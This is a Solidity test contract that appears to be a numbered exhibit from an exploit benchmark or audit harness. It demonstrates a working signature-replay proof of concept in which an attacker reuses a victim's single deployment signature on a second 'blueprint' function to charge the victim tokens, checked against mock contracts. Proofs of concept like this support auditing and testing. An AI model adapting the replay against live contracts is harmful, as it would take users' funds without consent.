// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_277_L09_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    string private constant BASE64 = "base64Proposal";
    string private constant SERVER = "app.crestal.network";

    function _setupPayment() private {
        address victim = vm.addr(PK);
        mockToken.mint(victim, 1000);

        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100);
    }

    function _signDeployment() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, BASE64, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address victim = vm.addr(PK);
        address attacker = address(0xB0B);

        _setupPayment();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes memory sig = _signDeployment();

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId, BASE64, address(0), SERVER, address(mockToken), sig
        );

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId, requestID);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, BASE64, sig
        );

        assertEq(mockToken.balanceOf(victim), 900, "victim not charged via signature replay");
    }
}
